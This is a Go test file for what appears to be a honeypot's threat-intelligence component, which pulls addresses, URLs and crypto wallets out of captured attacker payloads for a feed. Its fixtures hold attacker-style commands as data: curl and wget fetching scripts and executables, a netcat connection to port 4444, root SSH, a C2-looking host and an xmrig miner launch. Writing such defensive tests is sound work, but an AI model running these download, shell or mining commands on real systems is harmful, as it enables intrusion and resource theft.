package core

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

// intelServer is a server of the shipped persona with an in-memory feed store and a telemetry log.
func intelServer(t *testing.T) (*Server, *intelLog) {
	t.Helper()
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	return s, &log
}

// eventsOf is the logged events named name.
func eventsOf(l *intelLog, name string) (out []map[string]any) {
	for _, line := range strings.Split(l.String(), "\n") {
		var ev map[string]any
		if json.Unmarshal([]byte(line), &ev) == nil && ev["event"] == name {
			out = append(out, ev)
		}
	}
	return out
}

// docAddr is the i-th of 512 documentation addresses.
func docAddr(i int) string {
	if i < 256 {
		return fmt.Sprintf("192.0.2.%d", i)
	}
	return fmt.Sprintf("198.51.100.%d", i-256)
}

// A payload's list of targets (a scan task) adds none of its bare addresses to the store, only one
// "targets" event; the addresses it dials, with a port or after a dial word, are recorded.
func TestTargetListIOCs(t *testing.T) {
	s, log := intelServer(t)
	a, _ := s.T.Resolve(nil, "ua:x|192.0.2.66")
	var list []string
	for i := 1; i <= 20; i++ {
		list = append(list, fmt.Sprintf("198.51.100.%d", i))
	}
	text := "SCAN|" + strings.Join(list, ",") + ",10.20.0.5 ; curl -s http://203.0.113.80/fleet_scan.ps1 -o f.ps1 ; nc 203.0.113.81 4444 ; " +
		"ssh -p 2222 root@203.0.113.82 ; redis-cli -h 203.0.113.83 ping ; echo 203.0.113.84:8080"
	s.textIntel(a, "web", "process", text, true)
	s.textIntel(a, "web", "process", text, true) // the same list again
	c := s.T.IOC
	c.mu.Lock()
	var missing, extra []string
	for _, v := range []string{"203.0.113.80:80", "203.0.113.81", "203.0.113.82", "203.0.113.83", "203.0.113.84:8080"} {
		if c.obs["addr\x00"+v] == nil {
			missing = append(missing, v)
		}
	}
	for _, v := range append(slices.Clone(list), "10.20.0.5") {
		if c.obs["addr\x00"+v] != nil {
			extra = append(extra, v)
		}
	}
	c.mu.Unlock()
	if len(missing)+len(extra) > 0 {
		t.Errorf("missing %q; from the list %q", missing, extra)
	}
	var targets []map[string]any
	for _, ev := range eventsOf(log, "ioc") {
		if ev["kind"] == "targets" {
			targets = append(targets, ev)
		}
	}
	all := append(slices.Clone(list), "10.20.0.5", "203.0.113.81", "203.0.113.82", "203.0.113.83")
	h := sha256.Sum256([]byte(strings.Join(slices.Sorted(slices.Values(all)), "\n")))
	if len(targets) != 1 || targets[0]["count"] != float64(len(all)) || targets[0]["value"] != hex.EncodeToString(h[:]) || targets[0]["feed"] != false ||
		fmt.Sprint(targets[0]["sample"]) != fmt.Sprint(list[:8]) {
		t.Errorf("targets events: %v", targets)
	}
	// a text with a few bare addresses keeps them all
	s.textIntel(a, "web", "process", "ping -c1 198.51.100.30; ping -c1 198.51.100.31; ping -c1 198.51.100.32", true)
	c.mu.Lock()
	few := c.obs["addr\x00198.51.100.30"] != nil && c.obs["addr\x00198.51.100.32"] != nil
	c.mu.Unlock()
	if !few {
		t.Error("a short text's bare addresses were not recorded")
	}
}

// A source's full share of bare addresses leaves room for the addresses it dials, and each drop it
// makes is counted in "ioc_dropped" events (at the 1st, 2nd, 4th... drop).
func TestIOCShareDrops(t *testing.T) {
	s, log := intelServer(t)
	b, _ := s.T.Resolve(nil, "ua:z|192.0.2.67")
	id := s.T.Root(b).ID
	lim := iocCaps["addr"][1]
	for i := range lim + 5 {
		s.T.See("addr", docAddr(i), "web", id, "", "", "note")
	}
	s.T.See("addr", "203.0.113.90:80", "web", id, "", "", "note")
	c := s.T.IOC
	c.mu.Lock()
	dial, last := c.obs["addr\x00203.0.113.90:80"] != nil, c.obs["addr\x00"+docAddr(lim)] != nil
	c.mu.Unlock()
	if !dial || last {
		t.Errorf("the dialled address recorded %v; the address past the share %v", dial, last)
	}
	var counts []any
	for _, ev := range eventsOf(log, "ioc_dropped") {
		if ev["kind"] != "addr" || ev["src"] != id || ev["adversary"] != id {
			t.Errorf("drop event %v", ev)
		}
		counts = append(counts, ev["dropped"])
	}
	if fmt.Sprint(counts) != "[1 2 4]" {
		t.Errorf("drop counts %v", counts)
	}
}

// A URL is recorded as its origin and as its path without user info, query and fragment, unless it
// holds a secret issued to the session or names the world; the feed reports such a path.
func TestURLPathIOCs(t *testing.T) {
	s, _ := intelServer(t)
	a, _ := s.T.Resolve(nil, "ua:x|192.0.2.68")
	secret := s.T.Issue(a, "ssh", "bwpadmin@bwp-db01")
	w := s.P.world
	host := strings.ToLower(w.Hosts[0].Hostname)
	text := "curl -s 'http://203.0.113.80/ps/ball_b64.ps1?t=1#x' -o b.ps1; wget http://u:p@198.51.100.70:8080/file/agent.exe; " +
		"curl http://www." + w.Domain + "/a/b; curl http://203.0.113.71/k/" + secret + "/x; curl http://203.0.113.72/up/" + host + "/d"
	s.textIntel(a, "web", "process", text, true)
	c := s.T.IOC
	c.mu.Lock()
	var urls []string
	for _, o := range c.obs {
		if o.Kind == "url" {
			urls = append(urls, o.Value)
		}
	}
	c.mu.Unlock()
	for _, v := range []string{"http://203.0.113.80/", "http://203.0.113.80/ps/ball_b64.ps1", "http://198.51.100.70:8080/file/agent.exe"} {
		if !slices.Contains(urls, v) {
			t.Errorf("no URL %s: %q", v, urls)
		}
	}
	for _, v := range urls {
		if strings.ContainsAny(v, "?#@") || strings.Contains(v, "/a/b") || strings.Contains(v, secret) || strings.Contains(v, host) {
			t.Errorf("URL %s", v)
		}
	}
	// the feed reports a path; not one with user info or a query, nor one that names the world
	for v, want := range map[string]bool{
		"http://c2.labrea-test-relay.net/ps/ball_b64.ps1": true,
		"http://c2.labrea-test-relay.net/a?b=1":           false,
		"http://u:p@c2.labrea-test-relay.net/a":           false,
		"http://c2.labrea-test-relay.net/up/" + host:      false,
	} {
		if _, ok := c.reportable(&Observable{Kind: "url", Value: v, Services: []string{"web"}, Note: "n"}, 2, nil, true); ok != want {
			t.Errorf("reportable(%s) = %v", v, ok)
		}
	}
}

// URLs with a path that an older store holds leave it when it loads, once; origins stay.
func TestCleanURLPaths(t *testing.T) {
	when := time.Date(2026, 12, 20, 1, 19, 22, 0, time.UTC)
	url := func(v string) *Observable {
		return &Observable{Kind: "url", Value: v, First: when, Last: when, Count: 1, Services: []string{"payload"}, Advs: []string{"x"}, Note: "n", Src: "x"}
	}
	path := writeStore(t, []*Observable{url("http://203.0.113.5/"), url("http://203.0.113.5/a/b")}, map[string]*advIOC{"x": {Stage: 2, Last: when}}, "victim-lists")
	c, err := LoadIOCs(path, nil)
	if err != nil || len(c.obs) != 1 || c.obs["url\x00http://203.0.113.5/"] == nil || !slices.Contains(c.cleaned, "url-paths") {
		t.Fatalf("%v: %d observables, cleaned %q", err, len(c.obs), c.cleaned)
	}
	c.See("url", "http://203.0.113.5/c/d", "payload", "x", "", "", "n")
	if err := c.Save(); err != nil {
		t.Fatal(err)
	}
	if d, err := LoadIOCs(path, nil); err != nil || d.obs["url\x00http://203.0.113.5/c/d"] == nil {
		t.Fatalf("reloaded: %v", err)
	}
}

// writeStore writes a store file of observables and adversaries, as an older La Brea did (no
// cleanups recorded unless cleaned is given).
func writeStore(t *testing.T, obs []*Observable, advs map[string]*advIOC, cleaned ...string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "iocs.json")
	b, err := json.Marshal(iocFile{Created: time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC), Observables: obs, Adversaries: advs, Cleaned: cleaned})
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, b, 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

// The bare addresses an older La Brea took from target lists leave the store when it loads, once.
// The fixture is shaped like the deployment's store: two lists of 16 (public, private), each one
// task's text, from one adversary; and what stays: a text's single address, a URL's address with
// its port, and the addresses in a program's strings.
func TestCleanVictimLists(t *testing.T) {
	when := time.Date(2026, 12, 20, 19, 23, 12, 0, time.UTC)
	obs := []*Observable{}
	add := func(v, note, svc, src string) {
		obs = append(obs, &Observable{Kind: "addr", Value: v, First: when, Last: when, Count: 1, Services: []string{svc}, Advs: []string{"listadv"}, Note: note, Src: src})
	}
	for i := 1; i <= 16; i++ {
		add(fmt.Sprintf("198.51.100.%d", i), strings.Repeat("a", 64), "http", "listadv")
		add(fmt.Sprintf("10.10.0.%d", i), strings.Repeat("b", 64), "http", "listadv")
	}
	for i := 1; i <= 5; i++ {
		add(fmt.Sprintf("203.0.113.%d", 100+i), strings.Repeat("c", 64), "payload", "listadv")
	}
	add("203.0.113.9", strings.Repeat("d", 64), "http", "listadv")
	add("203.0.113.80:80", strings.Repeat("e", 64), "http", "listadv")
	obs = append(obs, &Observable{Kind: "ip", Value: "198.51.100.200", First: when, Last: when, Count: 3, Services: []string{"http"}, Advs: []string{"listadv"}, Stage: 2, Src: "198.51.100.0/24"})
	advs := map[string]*advIOC{"listadv": {Stage: 2, Last: when}}
	keep := []string{"addr\x00203.0.113.9", "addr\x00203.0.113.80:80", "addr\x00203.0.113.101", "addr\x00203.0.113.105", "ip\x00198.51.100.200"}

	path := writeStore(t, obs, advs)
	c, err := LoadIOCs(path, nil)
	if err != nil {
		t.Fatal(err)
	}
	c.mu.Lock()
	n, share := len(c.obs), c.n["addr\x00listadv"]
	var lost []string
	for _, k := range keep {
		if c.obs[k] == nil {
			lost = append(lost, k)
		}
	}
	c.mu.Unlock()
	if n != 8 || share != 7 || len(lost) > 0 || !slices.Contains(c.cleaned, "victim-lists") {
		t.Fatalf("%d observables, share %d, lost %q, cleaned %q", n, share, lost, c.cleaned)
	}
	// it runs once: what this version records stays across a restart
	for i := 1; i <= 5; i++ {
		c.See("addr", fmt.Sprintf("198.51.100.%d", 40+i), "http", "listadv", "", "", strings.Repeat("f", 64))
	}
	if err := c.Save(); err != nil {
		t.Fatal(err)
	}
	if d, err := LoadIOCs(path, nil); err != nil || len(d.obs) != 13 {
		t.Fatalf("reloaded: %v, %d observables", err, len(d.obs))
	}
	// a store that had it keeps its lists
	if d, err := LoadIOCs(writeStore(t, obs, advs, "victim-lists"), nil); err != nil || len(d.obs) != len(obs) {
		t.Fatalf("a cleaned store: %v, %d of %d observables", err, len(d.obs), len(obs))
	}
}

// .NET names that read as hosts under .net and .io are well known: never reported.
func TestFeedBenignDotNet(t *testing.T) {
	c, _ := LoadIOCs("", nil)
	for _, h := range []string{"asp.net", "www.asp.net", "microsoft.net", "system.io", "system.net", "dot.net"} {
		if c.reportableHost(h) {
			t.Errorf("%s is reportable", h)
		}
	}
}

const testBase58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"

// bundleIndicators is the feed's indicators by pattern.
func bundleIndicators(t *testing.T, c *IOCs) map[string]map[string]any {
	t.Helper()
	out := map[string]map[string]any{}
	for _, x := range checkBundle(t, must(c.Bundle())) {
		if x["type"] == "indicator" && x["revoked"] != true {
			out[x["pattern"].(string)] = x
		}
	}
	return out
}

// A wallet in a payload is an IOC: next to a mining pool it is a miner's payout address, which
// makes its adversary hostile and is reported at confidence 50; alone it is reported at 15.
func TestWalletIOCs(t *testing.T) {
	s := load(t)
	s.T.IOC, _ = LoadIOCs("", s.P)
	miner, _ := s.T.Resolve(nil, "ua:x|192.0.2.64")
	note, _ := s.T.Resolve(nil, "ua:y|192.0.2.65")
	xmr := "4" + strings.Repeat(testBase58, 2)[7:101] // made up, of the right shape
	other := "8" + strings.Repeat(testBase58, 3)[30:124]
	s.textIntel(miner, "web", "process", "nohup ./xmrig -o pool.example.com:443 -u "+xmr+".w1 -p x &", true)
	s.textIntel(note, "web", "process", "echo pay to "+other+" > /tmp/README.txt", true)
	c := s.T.IOC
	c.mu.Lock()
	m, o := c.obs["wallet\x00"+xmr], c.obs["wallet\x00"+other]
	var why []string
	if a := c.adv[s.T.Root(miner).ID]; a != nil {
		why = a.Why
	}
	c.mu.Unlock()
	if m == nil || !m.Hostile || o == nil || o.Hostile || !slices.Contains(why, "payload") {
		t.Fatalf("store: %+v %+v %q", m, o, why)
	}
	c.flag(s.T.Root(note).ID, "login") // hostile for another reason
	inds := bundleIndicators(t, c)
	if x := inds["[cryptocurrency-wallet:value = '"+xmr+"']"]; x == nil || x["confidence"] != 50.0 || !slices.Contains(x["indicator_types"].([]any), "malicious-activity") {
		t.Errorf("the miner's wallet: %v", x)
	}
	if x := inds["[cryptocurrency-wallet:value = '"+other+"']"]; x == nil || x["confidence"] != 15.0 {
		t.Errorf("the other wallet: %v", x)
	}
}
